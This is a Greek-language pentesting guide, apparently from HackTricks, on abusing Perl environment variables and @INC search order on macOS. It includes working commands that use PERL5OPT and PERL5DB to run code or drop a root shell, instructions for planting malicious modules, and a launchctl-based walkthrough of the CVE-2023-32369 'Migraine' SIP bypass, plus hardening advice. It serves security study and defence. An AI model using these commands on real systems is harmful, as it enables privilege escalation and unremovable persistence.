# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>Έγχυση σε εφαρμογές Perl του macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>Μέσω των μεταβλητών περιβάλλοντος `PERL5OPT` και `PERL5LIB`

Χρησιμοποιώντας τη μεταβλητή περιβάλλοντος **`PERL5OPT`** , είναι δυνατό να κάνετε το **Perl** να εκτελεί αυθαίρετες εντολές κατά την εκκίνηση του διερμηνευτή (ακόμη και **πριν** αναλυθεί η πρώτη γραμμή του στοχευμένου σεναρίου).  
Για παράδειγμα, δημιουργήστε αυτό το σενάριο:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Τώρα **εξαγάγετε τη μεταβλητή περιβάλλοντος** και εκτελέστε το σενάριο **perl** :

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Μια άλλη επιλογή είναι να δημιουργήσετε μια λειτουργική μονάδα Perl (π.χ. `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Στη συνέχεια, χρησιμοποιήστε τις μεταβλητές περιβάλλοντος ώστε η λειτουργική μονάδα να εντοπιστεί και να φορτωθεί αυτόματα:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Άλλες ενδιαφέρουσες μεταβλητές περιβάλλοντος

- **`PERL5DB`** – όταν ο διερμηνευτής εκκινείται με τη σημαία **`-d`** (εντοπισμός σφαλμάτων), το περιεχόμενο της `PERL5DB` εκτελείται ως κώδικας Perl *μέσα* στο περιβάλλον του προγράμματος εντοπισμού σφαλμάτων.  
  Αν μπορείτε να επηρεάσετε τόσο το περιβάλλον **όσο και** τις σημαίες γραμμής εντολών μιας προνομιούχας διεργασίας Perl, μπορείτε να κάνετε κάτι όπως:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – στα Windows αυτή η μεταβλητή καθορίζει ποιο εκτελέσιμο κέλυφος θα χρησιμοποιεί το Perl όταν χρειάζεται να εκκινήσει ένα κέλυφος. Αναφέρεται εδώ μόνο για πληρότητα, καθώς δεν αφορά το macOS.

Παρόλο που η `PERL5DB` απαιτεί την επιλογή `-d`, είναι συνηθισμένο να συναντάμε σενάρια συντήρησης ή εγκατάστασης που εκτελούνται ως *root* με ενεργοποιημένη αυτή τη σημαία για αναλυτική αντιμετώπιση προβλημάτων, καθιστώντας τη μεταβλητή έγκυρο διάνυσμα κλιμάκωσης προνομίων.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Μέσω εξαρτήσεων (κατάχρηση του @INC)

Μπορείτε να εμφανίσετε τη διαδρομή αναζήτησης συμπερίληψης του Perl (**`@INC`**) εκτελώντας:

```bash
perl -e 'print join("\n", @INC)'
```

Η τυπική έξοδος στο macOS 13/14 μοιάζει με την εξής:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Ορισμένοι από τους φακέλους που επιστρέφονται δεν υπάρχουν καν. Ωστόσο, ο **`/Library/Perl/5.30`** υπάρχει, *δεν* προστατεύεται από το SIP και βρίσκεται *πριν από* τους φακέλους που προστατεύονται από το SIP. Επομένως, αν μπορείτε να γράψετε ως *root* , μπορείτε να τοποθετήσετε μια κακόβουλη λειτουργική μονάδα (π.χ. `File/Basename.pm`), η οποία θα φορτώνεται *κατά προτεραιότητα* από κάθε προνομιούχο σενάριο που εισάγει αυτή τη λειτουργική μονάδα.

> [!WARNING]
> Εξακολουθείτε να χρειάζεστε **δικαιώματα root** για εγγραφή στο `/Library/Perl`, και το macOS θα εμφανίσει ένα μήνυμα **TCC** που ζητά *Πλήρη πρόσβαση στον δίσκο* για τη διεργασία που εκτελεί την εγγραφή.

Για παράδειγμα, αν ένα σενάριο εισάγει το **`use File::Basename;`** , θα ήταν δυνατό να δημιουργηθεί το `/Library/Perl/5.30/File/Basename.pm` με κώδικα που ελέγχεται από τον εισβολέα.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Παράκαμψη SIP μέσω του Βοηθού μετεγκατάστασης (CVE-2023-32369 «Migraine»)

Τον Μάιο του 2023, η Microsoft αποκάλυψε το **CVE-2023-32369**, με το παρατσούκλι **Migraine**, μια τεχνική μετά την παραβίαση που επιτρέπει σε έναν εισβολέα με δικαιώματα *root* να **παρακάμψει πλήρως την Προστασία ακεραιότητας συστήματος (SIP)**.  
Το ευάλωτο στοιχείο είναι το **`systemmigrationd`**, ένας δαίμονας με δικαίωμα **`com.apple.rootless.install.heritable`**. Κάθε θυγατρική διεργασία που εκκινείται από αυτόν τον δαίμονα κληρονομεί το δικαίωμα και, επομένως, εκτελείται **εκτός** των περιορισμών του SIP.<sup>[[1]](#references)</sup>

Μεταξύ των θυγατρικών διεργασιών που εντόπισαν οι ερευνητές βρίσκεται ο διερμηνευτής της Apple:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Επειδή το Perl λαμβάνει υπόψη τη `PERL5OPT` (και το Bash τη `BASH_ENV`), αρκεί να δηλητηριάσετε το *περιβάλλον* του δαίμονα για να αποκτήσετε αυθαίρετη εκτέλεση σε περιβάλλον χωρίς SIP:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

Όταν εκτελείται το `migrateLocalKDC`, το `/usr/bin/perl` ξεκινά με την κακόβουλη μεταβλητή `PERL5OPT` και εκτελεί το `/private/tmp/migraine.sh` *πριν ενεργοποιηθεί ξανά το SIP*. Από αυτό το σκριπτ μπορείτε, για παράδειγμα, να αντιγράψετε ένα κακόβουλο φορτίο μέσα στο **`/System/Library/LaunchDaemons`** ή να ορίσετε το εκτεταμένο χαρακτηριστικό `com.apple.rootless`, ώστε ένα αρχείο να είναι **αδύνατο να διαγραφεί**.

Η Apple διόρθωσε το πρόβλημα στα macOS **Ventura 13.4**, **Monterey 12.6.6** και **Big Sur 11.7.7**, αλλά τα παλαιότερα ή μη ενημερωμένα συστήματα παραμένουν ευάλωτα.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Συστάσεις για ενίσχυση της ασφάλειας

1. **Εκκαθαρίστε τις επικίνδυνες μεταβλητές** – οι προνομιούχες υπηρεσίες launchdaemon ή οι εργασίες cron θα πρέπει να ξεκινούν με καθαρό περιβάλλον (`launchctl unsetenv PERL5OPT`, `env -i` κ.λπ.).
2. **Αποφύγετε την εκτέλεση διερμηνευτών ως root** , εκτός αν είναι απολύτως απαραίτητο. Χρησιμοποιήστε μεταγλωττισμένα εκτελέσιμα αρχεία ή αφαιρέστε τα προνόμια εγκαίρως.
3. **Προσθέστε στα σκριπτ του προμηθευτή την επιλογή `-T` (λειτουργία taint)** , ώστε η Perl να αγνοεί το `PERL5OPT` και άλλες μη ασφαλείς επιλογές όταν είναι ενεργοποιημένος ο έλεγχος taint.
4. **Διατηρείτε το macOS ενημερωμένο** – το «Migraine» έχει διορθωθεί πλήρως στις τρέχουσες εκδόσεις.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Ιστολόγιο Ασφαλείας της Microsoft – Νέα ευπάθεια στο macOS, το Migraine, θα μπορούσε να παρακάμψει την Προστασία Ακεραιότητας Συστήματος (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS: Μέρος 1 - Παράκαμψη SIP](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
